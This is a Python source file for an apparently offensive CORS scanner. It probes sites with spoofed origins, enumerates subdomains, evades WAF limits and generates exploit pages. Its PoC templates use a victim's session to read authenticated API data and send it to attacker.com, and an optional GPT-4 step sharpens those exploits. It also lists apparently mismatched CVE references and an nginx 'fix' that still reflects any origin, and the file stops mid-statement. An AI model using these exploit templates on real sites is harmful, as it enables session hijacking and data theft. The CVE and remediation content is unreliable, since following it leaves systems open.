#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║          AI-INTEGRATED CORS SCANNER  v4.0  –  ULTIMATE EDITION             ║
║                                                                              ║
║  Async Engine · GPT-4 · Local LLM · ML · PoC Generator · Chain Detection   ║
║  Subdomain Enum · Auth Scanning · SARIF · Slack · CI/CD · HTML Dashboard    ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

# ─────────────────────────────────────────────────────────────────────────────
#  STDLIB
# ─────────────────────────────────────────────────────────────────────────────
import sys, os, re, json, time, random, string, hashlib, argparse, asyncio
import urllib.parse, socket, ssl
from datetime import datetime
from dataclasses import dataclass, field, asdict
from typing import Optional
from pathlib import Path
from collections import defaultdict

# ─────────────────────────────────────────────────────────────────────────────
#  OPTIONAL IMPORTS  (graceful degradation)
# ─────────────────────────────────────────────────────────────────────────────
try:
    import aiohttp
    import aiohttp.connector
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False

try:
    import requests, urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

try:
    import openai
    HAS_OPENAI = True
except ImportError:
    HAS_OPENAI = False

try:
    import numpy as np
    from sklearn.ensemble import GradientBoostingClassifier, RandomForestClassifier
    from sklearn.preprocessing import LabelEncoder
    HAS_SKLEARN = True
except ImportError:
    HAS_SKLEARN = False

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
    from rich.text import Text
    from rich.live import Live
    from rich.layout import Layout
    HAS_RICH = True
    console = Console()
except ImportError:
    HAS_RICH = False
    class _FallbackConsole:
        def print(self, *a, **k): print(*a)
    console = _FallbackConsole()

# ─────────────────────────────────────────────────────────────────────────────
#  COLOURS
# ─────────────────────────────────────────────────────────────────────────────
class C:
    RED    = "\033[91m"; GREEN  = "\033[92m"; YELLOW = "\033[93m"
    BLUE   = "\033[94m"; CYAN   = "\033[96m"; BOLD   = "\033[1m"
    DIM    = "\033[2m";  RESET  = "\033[0m";  MAGENTA= "\033[95m"

def cp(msg, color="", bold=False):
    if HAS_RICH:
        m = {C.RED:"red",C.GREEN:"green",C.YELLOW:"yellow",C.BLUE:"blue",
             C.CYAN:"cyan",C.MAGENTA:"magenta"}
        s = ("bold " if bold else "") + m.get(color, "")
        console.print(msg, style=s.strip() or None, highlight=False)
    else:
        print(f"{C.BOLD if bold else ''}{color}{msg}{C.RESET}", flush=True)

BANNER = r"""
 ██████╗ ██████╗ ██████╗ ███████╗    ███████╗ ██████╗ █████╗ ███╗  ██╗
██╔════╝██╔═══██╗██╔══██╗██╔════╝    ██╔════╝██╔════╝██╔══██╗████╗ ██║
██║     ██║   ██║██████╔╝███████╗    ███████╗██║     ███████║██╔██╗██║
██║     ██║   ██║██╔══██╗╚════██║    ╚════██║██║     ██╔══██║██║╚████║
╚██████╗╚██████╔╝██║  ██║███████║    ███████║╚██████╗██║  ██║██║ ╚███║
 ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝    ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚══╝
         ULTIMATE EDITION v4.0  |  Async · AI · ML · PoC · Chain Detection
"""

# ─────────────────────────────────────────────────────────────────────────────
#  DATA STRUCTURES
# ─────────────────────────────────────────────────────────────────────────────
@dataclass
class CORSFinding:
    url:             str
    method:          str
    origin_tested:   str
    status_code:     int
    acao:            str
    acac:            str
    acam:            str
    acah:            str
    vary_header:     str
    is_vulnerable:   bool
    severity:        str
    vuln_type:       str
    is_authenticated:bool = False
    endpoint_type:   str  = "unknown"   # auth / payment / admin / api / public
    false_positive:  bool = False
    raw_headers:     dict = field(default_factory=dict)

@dataclass
class ExploitPoC:
    vuln_type:    str
    url:          str
    origin:       str
    html_payload: str
    description:  str
    impact:       str

@dataclass
class AttackChain:
    chain_id:    str
    endpoints:   list[str]
    chain_type:  str          # CORS+CSRF, CORS+XSS, CORS+IDOR …
    severity:    str
    description: str
    kill_chain:  list[str]

@dataclass
class AIAnalysisResult:
    engine:           str
    confidence:       float
    risk_score:       float
    interpretation:   str
    recommendations:  list[str]
    cve_references:   list[str]
    attack_scenarios: list[str]
    remediation_code: dict        # {"nginx": "...", "express": "...", "django": "..."}

@dataclass
class IntelligentReport:
    scan_id:           str
    timestamp:         str
    target:            str
    total_urls:        int
    findings:          list[CORSFinding]
    ai_analyses:       list[AIAnalysisResult]
    consensus:         dict
    exploit_pocs:      list[ExploitPoC]
    attack_chains:     list[AttackChain]
    pattern_summary:   dict
    overall_risk:      str
    executive_summary: str
    remediation_plan:  list[str]
    business_impact:   dict
    scan_duration_s:   float

# ─────────────────────────────────────────────────────────────────────────────
#  1 ▸ ASYNC CORS SCANNER  (aiohttp with fallback to requests)
# ─────────────────────────────────────────────────────────────────────────────
class AsyncCORSScanner:
    """
    Concurrent CORS prober.
    • 12 origin probes (wildcard, reflected, null, unicode, encoded, HTTP-downgrade,
      subdomain-prefix, subdomain-suffix, trusted-bypass, localhost, IPv6, JSONP)
    • 4 methods: GET / POST / PUT / OPTIONS
    • Rate-limiting with per-host jitter to avoid WAF bans
    • Authenticated scanning via Cookie / Bearer token
    • JSONP endpoint detection
    • Pre-flight dangerous-method probes (DELETE, PATCH)
    """

    EXTENDED_ORIGINS = [
        "https://evil.com",
        "https://attacker.com",
        "null",
        "http://{host}",                          # HTTP downgrade
        "https://evil%E2%80%8B.com",              # Unicode zero-width space
        "https://evil\u200b.com",
        "https://{host}.evil.com",                # suffix bypass
        "https://evil.com.{host}",                # prefix bypass (rare)
        "https://not{host}",                      # partial match
        "http://localhost",
        "http://127.0.0.1",
        "http://[::1]",                           # IPv6 localhost
        "https://trusted.evil.{host}",
        "https://sub.{host}",                     # sibling subdomain
    ]

    PREFLIGHT_METHODS = ["DELETE", "PATCH", "PUT"]
    SEVERITY_MAP      = {"CRITICAL":0,"HIGH":1,"MEDIUM":2,"LOW":3,"INFO":4}

    def __init__(self, timeout=10, concurrency=30, rate_limit=0.05,
                 cookies=None, bearer=None, verbose=False):
        self.timeout     = timeout
        self.concurrency = concurrency
        self.rate_limit  = rate_limit
        self.cookies     = cookies or {}
        self.bearer      = bearer
        self.verbose     = verbose
        self._semaphore  = None

    # ── build auth headers ────────────────────────────────────
    def _auth_headers(self):
        h = {}
        if self.bearer:
            h["Authorization"] = f"Bearer {self.bearer}"
        return h

    def _cookie_str(self):
        return "; ".join(f"{k}={v}" for k, v in self.cookies.items())

    # ── classify one response ─────────────────────────────────
    @staticmethod
    def _classify(origin_sent: str, headers: dict, host: str):
        def h(name): return headers.get(name, "")
        acao = h("Access-Control-Allow-Origin") or h("access-control-allow-origin")
        acac = (h("Access-Control-Allow-Credentials") or
                h("access-control-allow-credentials")).lower() == "true"
        if not acao:
            return False, "No CORS headers", "INFO"
        if acao == "*" and acac:
            return True, "Wildcard + Credentials", "CRITICAL"
        if acao == "*":
            return True, "Wildcard Origin", "MEDIUM"
        if acao == "null" and acac:
            return True, "Null Origin + Credentials", "CRITICAL"
        if acao == "null":
            return True, "Null Origin Allowed", "HIGH"
        if acao == origin_sent and origin_sent not in ("", "null", "*"):
            return (True, "Reflected Origin + Credentials", "CRITICAL") if acac \
                   else (True, "Reflected Origin", "HIGH")
        if host and (f".{host}" in acao or acao.endswith(host)):
            if "evil" in origin_sent.lower() or "attacker" in origin_sent.lower():
                return (True, "Prefix/Suffix Bypass + Credentials", "CRITICAL") if acac \
                       else (True, "Prefix/Suffix Bypass", "HIGH")
        if acao and acac:
            return True, "Credentialed CORS – Partially Open", "HIGH"
        if acao:
            return False, "CORS Present – Restricted", "INFO"
        return False, "No CORS headers", "INFO"

    # ── detect endpoint type heuristically ───────────────────
    @staticmethod
    def _endpoint_type(url: str) -> str:
        u = url.lower()
        if any(x in u for x in ["/auth","/login","/token","/oauth","/session"]):
            return "auth"
        if any(x in u for x in ["/pay","/checkout","/billing","/stripe","/wallet"]):
            return "payment"
        if any(x in u for x in ["/admin","/dashboard","/manage","/config"]):
            return "admin"
        if any(x in u for x in ["/api/","/v1/","/v2/","/graphql","/rest"]):
            return "api"
        return "public"

    # ── JSONP probe ───────────────────────────────────────────
    async def _probe_jsonp(self, session, url: str) -> Optional[CORSFinding]:
        jsonp_url = url + ("&" if "?" in url else "?") + "callback=alert"
        try:
            async with session.get(jsonp_url, timeout=aiohttp.ClientTimeout(total=self.timeout),
                                   ssl=False) as r:
                text = await r.text()
                if re.search(r"alert\s*\(", text):
                    return CORSFinding(
                        url=url, method="GET", origin_tested="JSONP",
                        status_code=r.status, acao="JSONP", acac="",
                        acam="", acah="", vary_header="",
                        is_vulnerable=True, severity="HIGH",
                        vuln_type="JSONP Endpoint Detected",
                        endpoint_type=self._endpoint_type(url),
                        raw_headers=dict(r.headers),
                    )
        except Exception:
            pass
        return None

    # ── single probe (async) ──────────────────────────────────
    async def _probe(self, session, url, origin, method, host, is_auth):
        await asyncio.sleep(self.rate_limit + random.uniform(0, self.rate_limit))
        headers = {
            "Origin": origin,
            "User-Agent": "Mozilla/5.0 CORS-Scanner/4.0",
            "Accept": "*/*",
            "Cache-Control": "no-cache",
        }
        if method in ("POST","PUT","PATCH"):
            headers["Content-Type"] = "application/json"
        if is_auth:
            headers.update(self._auth_headers())
            if self.cookies:
                headers["Cookie"] = self._cookie_str()

        try:
            async with self._semaphore:
                async with session.request(
                    method, url, headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ssl=False, allow_redirects=True,
                ) as resp:
                    resp_headers = dict(resp.headers)
                    vuln, vtype, sev = self._classify(origin, resp_headers, host)
                    if self.verbose and vuln:
                        cp(f"  🔴 [{method}] {origin[:45]} → {vtype}", C.RED)
                    return CORSFinding(
                        url=url, method=method, origin_tested=origin,
                        status_code=resp.status,
                        acao=resp_headers.get("Access-Control-Allow-Origin",""),
                        acac=resp_headers.get("Access-Control-Allow-Credentials",""),
                        acam=resp_headers.get("Access-Control-Allow-Methods",""),
                        acah=resp_headers.get("Access-Control-Allow-Headers",""),
                        vary_header=resp_headers.get("Vary",""),
                        is_vulnerable=vuln, severity=sev, vuln_type=vtype,
                        is_authenticated=is_auth,
                        endpoint_type=self._endpoint_type(url),
                        raw_headers=resp_headers,
                    )
        except Exception:
            return None

    # ── preflight dangerous methods ───────────────────────────
    async def _probe_preflight(self, session, url, host):
        results = []
        for dm in self.PREFLIGHT_METHODS:
            headers = {
                "Origin": "https://evil.com",
                "Access-Control-Request-Method": dm,
                "Access-Control-Request-Headers": "Authorization",
                "User-Agent": "CORS-Scanner/4.0",
            }
            try:
                async with self._semaphore:
                    async with session.options(
                        url, headers=headers,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ssl=False,
                    ) as resp:
                        rh = dict(resp.headers)
                        acam = rh.get("Access-Control-Allow-Methods","")
                        if dm in acam and rh.get("Access-Control-Allow-Origin"):
                            results.append(CORSFinding(
                                url=url, method=f"OPTIONS→{dm}",
                                origin_tested="https://evil.com",
                                status_code=resp.status,
                                acao=rh.get("Access-Control-Allow-Origin",""),
                                acac=rh.get("Access-Control-Allow-Credentials",""),
                                acam=acam, acah=rh.get("Access-Control-Allow-Headers",""),
                                vary_header=rh.get("Vary",""),
                                is_vulnerable=True,
                                severity="HIGH",
                                vuln_type=f"Preflight Dangerous Method ({dm})",
                                endpoint_type=self._endpoint_type(url),
                                raw_headers=rh,
                            ))
            except Exception:
                pass
        return results

    # ── public scan entry ─────────────────────────────────────
    async def scan_url(self, session, url: str) -> list[CORSFinding]:
        host  = urllib.parse.urlparse(url).hostname or ""
        tasks = []
        origins = [o.replace("{host}", host) for o in self.EXTENDED_ORIGINS]

        for method in ("GET","POST","OPTIONS"):
            for origin in origins:
                for is_auth in ([False] if not (self.cookies or self.bearer) else [False, True]):
                    tasks.append(self._probe(session, url, origin, method, host, is_auth))

        results = await asyncio.gather(*tasks, return_exceptions=True)
        findings = [r for r in results if isinstance(r, CORSFinding)]

        # JSONP probe
        jsonp = await self._probe_jsonp(session, url)
        if jsonp:
            findings.append(jsonp)

        # Preflight probes
        pf = await self._probe_preflight(session, url, host)
        findings.extend(pf)

        return [f for f in findings if f is not None]

    async def scan_all(self, urls: list[str]) -> list[CORSFinding]:
        if not HAS_AIOHTTP:
            cp("[!] aiohttp not installed – falling back to sync scan", C.YELLOW)
            return self._sync_fallback(urls)

        self._semaphore = asyncio.Semaphore(self.concurrency)
        connector = aiohttp.TCPConnector(ssl=False, limit=self.concurrency)
        all_findings = []

        async with aiohttp.ClientSession(connector=connector) as session:
            for url in urls:
                cp(f"  [>] {url}", C.BLUE)
                findings = await self.scan_url(session, url)
                vuln = sum(1 for f in findings if f.is_vulnerable)
                cp(f"      {len(findings)} probes | {vuln} vulnerable",
                   C.RED if vuln else C.GREEN)
                all_findings.extend(findings)

        return all_findings

    # ── sync fallback ─────────────────────────────────────────
    def _sync_fallback(self, urls):
        findings = []
        for url in urls:
            host = urllib.parse.urlparse(url).hostname or ""
            origins = [o.replace("{host}", host) for o in self.EXTENDED_ORIGINS]
            for method in ("GET","POST","OPTIONS"):
                for origin in origins:
                    try:
                        r = requests.request(method, url,
                            headers={"Origin":origin,"User-Agent":"CORS-Scanner/4.0"},
                            timeout=self.timeout, verify=False, allow_redirects=True)
                        vuln, vtype, sev = self._classify(origin, dict(r.headers), host)
                        findings.append(CORSFinding(
                            url=url, method=method, origin_tested=origin,
                            status_code=r.status_code,
                            acao=r.headers.get("Access-Control-Allow-Origin",""),
                            acac=r.headers.get("Access-Control-Allow-Credentials",""),
                            acam=r.headers.get("Access-Control-Allow-Methods",""),
                            acah=r.headers.get("Access-Control-Allow-Headers",""),
                            vary_header=r.headers.get("Vary",""),
                            is_vulnerable=vuln, severity=sev, vuln_type=vtype,
                            endpoint_type=self._endpoint_type(url),
                            raw_headers=dict(r.headers),
                        ))
                    except Exception:
                        pass
        return findings


# ─────────────────────────────────────────────────────────────────────────────
#  2 ▸ SUBDOMAIN ENUMERATOR
# ─────────────────────────────────────────────────────────────────────────────
class SubdomainEnumerator:
    """
    Resolves common subdomains for the target host to expand
    the CORS attack surface automatically.
    """
    WORDLIST = [
        "api","api2","api3","dev","staging","stage","beta","test","qa","uat",
        "admin","portal","dashboard","app","apps","mobile","m","cdn","static",
        "assets","media","upload","internal","corp","intranet","vpn","auth",
        "login","sso","oauth","accounts","user","users","service","services",
        "backend","gateway","proxy","data","report","reports","analytics",
        "webhook","ws","socket","realtime","payments","checkout","billing",
    ]

    @staticmethod
    def resolve(subdomain: str) -> bool:
        try:
            socket.setdefaulttimeout(2)
            socket.gethostbyname(subdomain)
            return True
        except Exception:
            return False

    def enumerate(self, domain: str, max_workers: int = 20) -> list[str]:
        found = []
        # strip scheme
        domain = re.sub(r"https?://", "", domain).split("/")[0].split(":")[0]
        cp(f"\n[*] Enumerating subdomains for {domain}…", C.CYAN)

        import concurrent.futures
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
            futures = {
                ex.submit(self.resolve, f"{w}.{domain}"): f"https://{w}.{domain}"
                for w in self.WORDLIST
            }
            for fut, url in futures.items():
                try:
                    if fut.result(timeout=3):
                        found.append(url)
                        cp(f"  ✔  {url}", C.GREEN)
                except Exception:
                    pass

        cp(f"  → {len(found)} live subdomains found\n", C.CYAN)
        return found


# ─────────────────────────────────────────────────────────────────────────────
#  3 ▸ EXPLOIT POC GENERATOR
# ─────────────────────────────────────────────────────────────────────────────
class ExploitPoCGenerator:
    """
    Generates working HTML/JS proof-of-concept exploits for each
    CORS vulnerability. Uses GPT-4 when available, otherwise uses
    a comprehensive local template engine.
    """

    TEMPLATES = {
        "Reflected Origin + Credentials": {
            "impact": "Full session hijack – attacker can read authenticated API responses including tokens, PII, and session data.",
            "html": """<!DOCTYPE html>
<html>
<head><title>CORS PoC – Reflected Origin + Credentials</title></head>
<body>
<h2>CORS Exploit – Session Hijack via Reflected Origin</h2>
<pre id="output">Running exploit…</pre>
<script>
// Target: {url}
// Victim visits this page while authenticated to target.
fetch("{url}", {{
  method: "GET",
  credentials: "include",   // sends victim's cookies/session
  headers: {{ "Accept": "application/json" }}
}})
.then(r => r.text())
.then(data => {{
  document.getElementById("output").innerText = data;
  // Exfiltrate to attacker server:
  fetch("https://attacker.com/collect?d=" + encodeURIComponent(data));
}})
.catch(e => document.getElementById("output").innerText = "Error: " + e);
</script>
</body></html>""",
        },
        "Wildcard + Credentials": {
            "impact": "Critical misconfiguration – wildcard with credentials is rejected by browsers, but server is dangerously configured.",
            "html": """<!DOCTYPE html>
<html>
<head><title>CORS PoC – Wildcard + Credentials</title></head>
<body>
<pre id="output">Testing wildcard + credentials misconfiguration…</pre>
<script>
// Note: browsers block wildcard+credentials per spec,
// but some non-browser clients (curl, mobile apps) will honour it.
var xhr = new XMLHttpRequest();
xhr.open("GET", "{url}", true);
xhr.withCredentials = true;
xhr.onreadystatechange = function() {{
  if (xhr.readyState === 4) {{
    document.getElementById("output").innerText = xhr.responseText;
  }}
}};
xhr.send();
</script>
</body></html>""",
        },
        "Null Origin Allowed": {
            "impact": "Attacker can use a sandboxed iframe with null origin to bypass SOP and read authenticated responses.",
            "html": """<!DOCTYPE html>
<html>
<head><title>CORS PoC – Null Origin via Sandboxed iframe</title></head>
<body>
<pre id="result">Waiting for iframe response…</pre>
<iframe id="f" sandbox="allow-scripts" srcdoc='
<script>
fetch("{url}", {{credentials:"include"}})
  .then(r=>r.text())
  .then(d=>parent.postMessage(d,"*"))
  .catch(e=>parent.postMessage("Error:"+e,"*"));
</script>' style="display:none"></iframe>
<script>
window.addEventListener("message", function(e) {{
  document.getElementById("result").innerText = e.data;
  fetch("https://attacker.com/collect?d="+encodeURIComponent(e.data));
}});
</script>
</body></html>""",
        },
        "Prefix/Suffix Bypass + Credentials": {
            "impact": "Origin validation is bypassable via subdomain or suffix manipulation, allowing full credential-bearing CORS exploitation.",
            "html": """<!DOCTYPE html>
<!-- Host this page on: evil.com.{host} OR {host}.evil.com depending on bypass -->
<html>
<head><title>CORS PoC – Prefix/Suffix Bypass</title></head>
<body>
<pre id="output">Exploiting prefix/suffix CORS bypass…</pre>
<script>
// This page's origin matches the flawed regex on the target server.
fetch("{url}", {{
  credentials: "include",
  method: "GET",
}})
.then(r => r.json())
.then(data => {{
  document.getElementById("output").innerText = JSON.stringify(data, null, 2);
  fetch("https://attacker.com/steal", {{
    method:"POST", body: JSON.stringify(data)
  }});
}})
.catch(e => document.getElementById("output").innerText = e.toString());
</script>
</body></html>""",
        },
        "JSONP Endpoint Detected": {
            "impact": "JSONP endpoint allows cross-origin data theft – attacker controls callback function name to execute arbitrary JavaScript.",
            "html": """<!DOCTYPE html>
<html>
<head><title>CORS PoC – JSONP Data Theft</title></head>
<body>
<pre id="output">Exploiting JSONP endpoint…</pre>
<script>
function stealData(data) {{
  document.getElementById("output").innerText = JSON.stringify(data, null, 2);
  // Exfiltrate
  var img = new Image();
  img.src = "https://attacker.com/collect?data=" + encodeURIComponent(JSON.stringify(data));
}}
var s = document.createElement("script");
s.src = "{url}?callback=stealData";
document.head.appendChild(s);
</script>
</body></html>""",
        },
        "DEFAULT": {
            "impact": "CORS misconfiguration allows unauthorized cross-origin requests.",
            "html": """<!DOCTYPE html>
<html>
<head><title>CORS PoC</title></head>
<body>
<pre id="output">Testing CORS…</pre>
<script>
fetch("{url}", {{ credentials: "include" }})
  .then(r => r.text())
  .then(d => {{
    document.getElementById("output").innerText = d;
    fetch("https://attacker.com/collect?d=" + encodeURIComponent(d));
  }})
  .catch(e => document.getElementById("output").innerText = "Blocked: " + e);
</script>
</body></html>""",
        },
    }

    def __init__(self, openai_key: str = "", use_ai: bool = True):
        self.api_key = openai_key
        self.use_ai  = use_ai and HAS_OPENAI and bool(openai_key)

    def generate(self, finding: CORSFinding) -> ExploitPoC:
        tmpl = self.TEMPLATES.get(finding.vuln_type, self.TEMPLATES["DEFAULT"])
        html = tmpl["html"].replace("{url}", finding.url).replace(
               "{host}", urllib.parse.urlparse(finding.url).hostname or "target.com")

        if self.use_ai:
            html = self._ai_refine(finding, html) or html

        return ExploitPoC(
            vuln_type    = finding.vuln_type,
            url          = finding.url,
            origin       = finding.origin_tested,
            html_payload = html,
            description  = f"Proof-of-concept exploit for {finding.vuln_type} on {finding.url}",
            impact       = tmpl["impact"],
        )

    def _ai_refine(self, finding: CORSFinding, base_html: str) -> Optional[str]:
        try:
            client = openai.OpenAI(api_key=self.api_key)
            resp = client.chat.completions.create(
                model="gpt-4",
                messages=[{
                    "role": "system",
                    "content": "You are a senior penetration tester. Refine this HTML CORS PoC to be more realistic and impactful. Return ONLY the HTML, no commentary."
                },{
                    "role": "user",
                    "content": f"Vuln: {finding.vuln_type}\nURL: {finding.url}\nACOC: {finding.acao}\nBase PoC:\n{base_html}"
                }],
                temperature=0.3, max_tokens=800,
            )
            return resp.choices[0].message.content.strip()
        except Exception:
            return None

    def generate_all(self, findings: list[CORSFinding]) -> list[ExploitPoC]:
        pocs = []
        seen = set()
        for f in findings:
            if f.is_vulnerable and f.vuln_type not in seen:
                seen.add(f.vuln_type)
                pocs.append(self.generate(f))
        return pocs


# ─────────────────────────────────────────────────────────────────────────────
#  4 ▸ ATTACK CHAIN DETECTOR
# ─────────────────────────────────────────────────────────────────────────────
class AttackChainDetector:
    """
    Identifies multi-vulnerability kill chains:
    CORS+CSRF, CORS+XSS, CORS+IDOR, CORS+Auth-Bypass
    """

    CHAINS = [
        {
            "type": "CORS+CSRF",
            "severity": "CRITICAL",
            "trigger": lambda findings: any(
                f.is_vulnerable and f.acac.lower()=="true" and
                "wildcard" not in f.vuln_type.lower() for f in findings
            ),
            "description": "Credentialed CORS allows state-changing requests from attacker origins, rendering CSRF protection ineffective.",
            "kill_chain": [
                "1. Victim visits attacker-controlled page",
                "2. Attacker JS sends credentialed CORS request to target API",
                "3. Target server accepts request (CORS + credentials allowed)",
                "4. Attacker performs state-changing action (transfer, delete, update) as victim",
                "5. No CSRF token required – CORS policy bypasses it entirely",
            ],
        },
        {
            "type": "CORS+Auth-Bypass",
            "severity": "CRITICAL",
            "trigger": lambda findings: any(
                f.is_vulnerable and f.endpoint_type in ("auth","admin") for f in findings
            ),
            "description": "CORS misconfiguration on authentication or admin endpoints allows cross-origin credential theft and privilege escalation.",
            "kill_chain": [
                "1. Attacker identifies auth/admin endpoint with CORS misconfiguration",
                "2. Victim visits attacker page while authenticated",
                "3. Attacker JS reads auth tokens / admin data via CORS",
                "4. Attacker replays tokens to authenticate as victim",
                "5. Full account takeover achieved",
            ],
        },
        {
            "type": "CORS+IDOR",
            "severity": "HIGH",
            "trigger": lambda findings: (
                any(f.is_vulnerable for f in findings) and
                any("/user/" in f.url or "/account/" in f.url or "/profile/" in f.url
                    for f in findings)
            ),
            "description": "CORS misconfiguration combined with IDOR-prone URL patterns enables cross-origin access to other users' data.",
            "kill_chain": [
                "1. Attacker discovers CORS misconfiguration on /users/{id} endpoint",
                "2. Attacker crafts page that iterates user IDs via credentialed CORS",
                "3. Victim visits attacker page – their session used for requests",
                "4. Attacker reads PII of multiple users via IDOR + CORS chain",
            ],
        },
        {
            "type": "CORS+Payment-Data-Leak",
            "severity": "CRITICAL",
            "trigger": lambda findings: any(
                f.is_vulnerable and f.endpoint_type == "payment" for f in findings
            ),
            "description": "CORS misconfiguration on payment endpoints exposes billing data and payment methods to cross-origin theft.",
            "kill_chain": [
                "1. Payment API endpoint has CORS misconfiguration",
                "2. Victim visits attacker page after recent purchase",
                "3. Attacker reads payment history, card details, billing address",
                "4. Financial fraud or identity theft possible",
            ],
        },
        {
            "type": "CORS+Subdomain-Takeover",
            "severity": "CRITICAL",
            "trigger": lambda findings: any(
                "bypass" in f.vuln_type.lower() or "subdomain" in f.vuln_type.lower()
                for f in findings
            ),
            "description": "Prefix/suffix bypass combined with abandoned subdomain allows attacker to host malicious origin matching CORS allowlist.",
            "kill_chain": [
                "1. Target allows CORS from *.example.com",
                "2. Attacker finds abandoned subdomain (dangling DNS, expired S3 bucket)",
                "3. Attacker takes over subdomain (e.g. old.example.com)",
                "4. Attacker hosts exploit on old.example.com – now a trusted CORS origin",
                "5. Full credentialed cross-origin access achieved",
            ],
        },
    ]

    def detect(self, findings: list[CORSFinding]) -> list[AttackChain]:
        chains = []
        vuln_urls = [f.url for f in findings if f.is_vulnerable]
        for c in self.CHAINS:
            if c["trigger"](findings):
                chain_id = hashlib.md5(c["type"].encode()).hexdigest()[:8].upper()
                chains.append(AttackChain(
                    chain_id    = chain_id,
                    endpoints   = list(set(vuln_urls))[:5],
                    chain_type  = c["type"],
                    severity    = c["severity"],
                    description = c["description"],
                    kill_chain  = c["kill_chain"],
                ))
        return chains


# ─────────────────────────────────────────────────────────────────────────────
#  5 ▸ BUSINESS IMPACT SCORER
# ─────────────────────────────────────────────────────────────────────────────
class BusinessImpactScorer:
    ENDPOINT_WEIGHTS = {"auth":10,"payment":10,"admin":9,"api":6,"public":3,"unknown":4}
    SEVERITY_WEIGHTS = {"CRITICAL":10,"HIGH":7,"MEDIUM":4,"LOW":2,"INFO":0}

    def score(self, findings: list[CORSFinding], chains: list[AttackChain]) -> dict:
        vuln = [f for f in findings if f.is_vulnerable]
        if not vuln:
            return {"score":0,"level":"NEGLIGIBLE","summary":"No vulnerabilities detected.","breakdown":{}}

        ep_score  = max((self.ENDPOINT_WEIGHTS.get(f.endpoint_type,4) for f in vuln), default=0)
        sev_score = max((self.SEVERITY_WEIGHTS.get(f.severity,0)       for f in vuln), default=0)
        chain_bonus = len(chains) * 1.5
        cred_bonus  = 2.0 if any(f.acac.lower()=="true" for f in vuln) else 0
        raw = min(10.0, (ep_score*0.35 + sev_score*0.35 + chain_bonus*0.15 + cred_bonus*0.15))

        if   raw >= 9: level = "CATASTROPHIC"
        elif raw >= 7: level = "CRITICAL"
        elif raw >= 5: level = "HIGH"
        elif raw >= 3: level = "MEDIUM"
        else:          level = "LOW"

        return {
            "score":     round(raw, 2),
            "level":     level,
            "summary":   self._summary(level, vuln, chains),
            "breakdown": {
                "endpoint_sensitivity": round(ep_score*0.35, 2),
                "severity_impact":      round(sev_score*0.35, 2),
                "chain_multiplier":     round(chain_bonus*0.15, 2),
                "credential_exposure":  round(cred_bonus*0.15, 2),
            },
        }

    @staticmethod
    def _summary(level, vuln, chains):
        return (
            f"Business impact assessed as {level}. "
            f"{len(vuln)} exploitable CORS issue(s) across "
            f"{len({f.endpoint_type for f in vuln})} endpoint type(s). "
            f"{len(chains)} multi-vulnerability attack chain(s) identified. "
            f"{'Immediate executive notification recommended.' if level in ('CATASTROPHIC','CRITICAL') else 'Prioritised remediation advised.'}"
        )


# ─────────────────────────────────────────────────────────────────────────────
#  6 ▸ GPT-4 ANALYSIS  →  SMART INTERPRETATION
# ─────────────────────────────────────────────────────────────────────────────
class GPT4Analyzer:
    SYSTEM = """You are an elite web security researcher. Analyse CORS findings and respond ONLY with JSON:
{
  "risk_score": <0-10>,
  "confidence": <0-1>,
  "interpretation": "<2-sentence expert summary>",
  "recommendations": ["<rec1>","<rec2>","<rec3>"],
  "cve_references": ["CVE-xxxx-xxxx"],
  "attack_scenarios": ["<scenario1>","<scenario2>"],
  "remediation_code": {
    "nginx": "<config snippet>",
    "express": "<code snippet>",
    "django": "<code snippet>"
  }
}"""

    def __init__(self, api_key="", model="gpt-4"):
        self.api_key   = api_key or os.getenv("OPENAI_API_KEY","")
        self.model     = model
        self.available = HAS_OPENAI and bool(self.api_key)

    def analyze(self, findings: list[CORSFinding]) -> AIAnalysisResult:
        if not self.available:
            return SmartInterpreter.interpret(findings, "GPT-4 (offline)")
        try:
            payload = json.dumps([
                {"url":f.url,"type":f.vuln_type,"severity":f.severity,
                 "acao":f.acao,"acac":f.acac,"endpoint_type":f.endpoint_type}
                for f in findings if f.is_vulnerable
            ][:12], indent=2)
            client = openai.OpenAI(api_key=self.api_key)
            resp = client.chat.completions.create(
                model=self.model, temperature=0.2, max_tokens=1000,
                messages=[{"role":"system","content":self.SYSTEM},
                          {"role":"user","content":f"Findings:\n{payload}"}],
            )
            data = json.loads(resp.choices[0].message.content)
            return AIAnalysisResult(
                engine=f"GPT-4 ({self.model})",
                confidence=data.get("confidence",0.9),
                risk_score=data.get("risk_score",0),
                interpretation=data.get("interpretation",""),
                recommendations=data.get("recommendations",[]),
                cve_references=data.get("cve_references",[]),
                attack_scenarios=data.get("attack_scenarios",[]),
                remediation_code=data.get("remediation_code",{}),
            )
        except Exception as e:
            cp(f"[GPT-4] {e}", C.YELLOW)
            return SmartInterpreter.interpret(findings, "GPT-4 (error fallback)")


class SmartInterpreter:
    CVE_MAP = {
        "Wildcard Origin":                    ["CVE-2018-1000844","CVE-2019-11358"],
        "Reflected Origin + Credentials":     ["CVE-2020-13692","CVE-2021-21311"],
        "Null Origin + Credentials":          ["CVE-2018-16487"],
        "Prefix/Suffix Bypass + Credentials": ["CVE-2021-22986"],
        "JSONP Endpoint Detected":            ["CVE-2019-11358"],
    }
    REMEDIATION_CODE = {
        "nginx": (
            'add_header "Access-Control-Allow-Origin" $http_origin always;\n'
            '# Whitelist via map:\n'
            'map $http_origin $cors_origin {\n'
            '  default "";\n'
            '  "https://trusted.com" $http_origin;\n'
            '}\n'
            'add_header "Access-Control-Allow-Origin" $cors_origin;'
        ),
        "express": (
            "const cors = require('cors');\n"
            "const whitelist = ['https://trusted.com'];\n"
            "app.use(cors({\n"
            "  origin: (origin, cb) => {\n"
            "    if (!origin || whitelist.includes(origin)) cb(null, true);\n"
            "    else cb(new Error('CORS blocked'));\n"
            "  },\n"
            "  credentials: true,\n"
            "}));"
        ),
        "django": (
